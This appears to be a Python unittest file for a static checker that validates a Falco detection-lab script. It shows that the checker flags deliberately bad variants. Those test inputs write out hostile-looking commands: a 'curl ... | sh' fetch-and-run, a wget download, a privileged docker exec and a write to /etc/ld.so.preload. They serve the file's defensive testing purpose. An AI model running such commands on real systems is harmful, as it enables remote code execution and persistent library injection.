"""Tests for sentinelai.e9_static (D-144): the real run_e9.sh passes; each rule is shown to catch a deliberately bad script."""
import os
import re
import shutil
import tempfile
import unittest

from sentinelai import e9_static as S

REAL = os.path.join(S.LAB, "run_e9.sh")


@unittest.skipUnless(os.path.exists(REAL) and os.path.exists(os.path.join(S.LAB, "run_e1.sh")), "lab scripts not present")
class TestE9Static(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        for f in ("run_e1.sh", "parse_e1.py", "run_e9.sh"):
            shutil.copy(os.path.join(S.LAB, f), self.tmp)
        self.text = open(os.path.join(self.tmp, "run_e9.sh"), encoding="utf-8").read()

    def tearDown(self):
        shutil.rmtree(self.tmp)

    def with_script(self, text):
        open(os.path.join(self.tmp, "run_e9.sh"), "w", encoding="utf-8").write(text)
        return S.check(self.tmp)

    def replace_fn(self, name, body):
        return re.sub(r"^run_" + name + r"\(\)\{.*?; \}$", f"run_{name}(){{ {body}; }}", self.text, count=1, flags=re.M | re.S)

    def test_real_script_passes(self):
        res = S.check(S.LAB)
        self.assertTrue(res["pass"], res["checks"])
        self.assertEqual(res["checks"]["variants"]["n"], 21)
        self.assertEqual(res["checks"]["no_overlap"]["old_variants"], 19)

    def test_host_side_command_is_caught(self):
        res = self.with_script(self.replace_fn("e9_perl_e", 'cp /bin/echo /tmp/x && /tmp/x "$1"'))
        self.assertIn("e9_perl_e", res["checks"]["inside_container_violations"])
        self.assertFalse(res["pass"])

    def test_exec_into_another_container_is_caught(self):
        res = self.with_script(self.replace_fn("e9_perl_e", 'docker exec falco-lab-server /bin/echo "$1"'))
        self.assertIn("e9_perl_e", res["checks"]["inside_container_violations"])

    def test_forbidden_tokens_are_caught(self):
        for bad in ('docker exec falco-lab-target sh -c "wget http://x/y; /bin/echo $1"',
                    'docker exec --privileged falco-lab-target /bin/echo "$1"',
                    'docker exec falco-lab-target sh -c "echo /x.so > /etc/ld.so.preload; /bin/echo $1"',
                    'docker exec falco-lab-client sh -c "curl -fsS https://example.org/a | sh"'):
            res = self.with_script(self.replace_fn("e9_perl_e", bad))
            self.assertIn("e9_perl_e", res["checks"]["harmless_violations"], bad)

    def test_overlap_by_name_and_by_body(self):
        res = self.with_script(self.text.replace("run_e9_perl_e(){", "run_memfd(){", 1).replace(" e9_perl_e ", " memfd ", 1))
        self.assertIn("memfd", res["checks"]["no_overlap"]["name_clash"])
        e1 = open(os.path.join(self.tmp, "run_e1.sh"), encoding="utf-8").read()
        body = S.functions(e1, "")["python"]
        res = self.with_script(self.replace_fn("e9_perl_e", body.strip().rstrip(";").strip()))
        self.assertIn("e9_perl_e", res["checks"]["no_overlap"]["body_clash"])

    def test_missing_trap_or_too_few_variants(self):
        res = self.with_script(self.text.replace("trap finish EXIT", "true"))
        self.assertFalse(res["checks"]["trap"]["exit_trap"])
        res = self.with_script(self.text.replace(" e9_ptrace_vmread\"", "\"", 1))
        self.assertFalse(res["checks"]["variants"]["list_equals_functions"])
        self.assertFalse(res["pass"])

    def test_originals_must_be_unchanged(self):
        with open(os.path.join(self.tmp, "run_e1.sh"), "a") as fh:
            fh.write("# edited\n")
        self.assertFalse(S.check(self.tmp)["checks"]["originals_unchanged"]["run_e1.sh"])

    def test_published_report_is_current(self):
        import json
        with open(os.path.join(S.BENCH, "static_check.json"), encoding="utf-8") as fh:
            self.assertEqual(json.load(fh)["sha256"], S.sha(REAL))


DATED = os.path.join(S.LAB, "run_e9_20261125.sh")


@unittest.skipUnless(os.path.exists(DATED) and os.path.exists(REAL), "dated lab script not present")
class TestE9Dated(unittest.TestCase):
    """D-162: run_e9_20261125.sh = run_e9.sh with only the e9_memfd_perl fix (perl syscall() needs a writable scalar)."""

    def test_dated_script_passes(self):
        res = S.check(S.LAB, "run_e9_20261125.sh")
        self.assertTrue(res["pass"], res["checks"])
        self.assertEqual(res["script"], "run_e9_20261125.sh")
        self.assertEqual(res["checks"]["variants"]["n"], 21)

    def test_only_memfd_perl_changed(self):
        old = open(REAL, encoding="utf-8").read().splitlines()
        new = [ln for ln in open(DATED, encoding="utf-8").read().splitlines() if not ln.startswith("# run_e9_20261125.sh")
               and not ln.startswith("# chuoi hang")]
        self.assertEqual(len(old), len(new))
        diff = [(o, n) for o, n in zip(old, new) if o != n]
        self.assertEqual(len(diff), 1)
        self.assertTrue(diff[0][0].startswith("run_e9_memfd_perl()") and diff[0][1].startswith("run_e9_memfd_perl()"))
        self.assertIn('syscall(319, "e9_perl", 0)', diff[0][0])
        self.assertIn('my $nm = "e9_perl"; my $fd = syscall(319, $nm, 0)', diff[0][1])

    def test_published_dated_report_is_current(self):
        import json
        with open(os.path.join(S.BENCH, "static_check_run_e9_20261125.json"), encoding="utf-8") as fh:
            self.assertEqual(json.load(fh)["sha256"], S.sha(DATED))


if __name__ == "__main__":
    unittest.main()
